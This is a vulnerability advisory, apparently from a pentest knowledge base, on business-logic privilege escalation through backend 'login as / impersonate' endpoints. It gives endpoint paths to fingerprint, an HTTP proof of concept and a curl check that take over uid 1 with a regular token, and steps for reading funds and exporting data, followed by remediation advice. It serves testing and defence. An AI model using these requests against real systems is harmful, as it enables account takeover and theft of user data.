---
title: Privilege Escalation in Backend "Switch User / Login As" Endpoint (Arbitrary Account Takeover)
cve: None (business logic)
severity: critical
cvss: 9.1
product: In-house customer service/agent backend
versions: Any
ports: 80, 443
keywords: impersonate, switch, login-as, customer service, privilege escalation, takeover
entry: /api/admin/user/loginAs?uid=1
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprinting

- Backends commonly have "Log in as this user" / "Act on behalf of customer" buttons, corresponding to endpoints such as:

```
/api/admin/user/loginAs?uid=       /api/admin/member/switch?memberId=
/api/cs/impersonate                /api/agent/loginAs?uid=
```

## Prerequisites

- Any account (regular member token or low-privilege customer service/agent).

## PoC

```http
### 1) Call the login-as endpoint with a regular token
GET /api/admin/user/loginAs?uid=1 HTTP/1.1
Authorization: Bearer <regular token>

# 200 with {"token":"..."} / {"sessionId":"..."} ⇒ direct takeover of the target account
```

```bash
# Verify identity after obtaining the token
curl -s https://target/api/user/info -H "Authorization: Bearer <returned token>"
```

## Exploitation Steps

1. Find the "login as" endpoint path in JS/backend pages, then hit it with a regular token.
2. `uid=1` is often the admin/super agent; the returned token means takeover.
3. If no token is returned, check for Set-Cookie (session swap); some return a redirect URL containing a ticket.
4. After takeover, inspect funds/profile data; with an admin account you can also change review statuses and export site-wide data.
5. Evidence: one 200 login-as request + reading info with the returned token; only test your own uid and uid 1.

## Remediation and Mitigation

- Login-as requires a strong role (super admin) + dual approval + full audit logging; tokens should be short-lived and flagged as `impersonated`.
- Completely forbid regular roles; enforce row-level authorization on the endpoint by uid.

## References

- OWASP API Security Top 10: API5 BFLA.
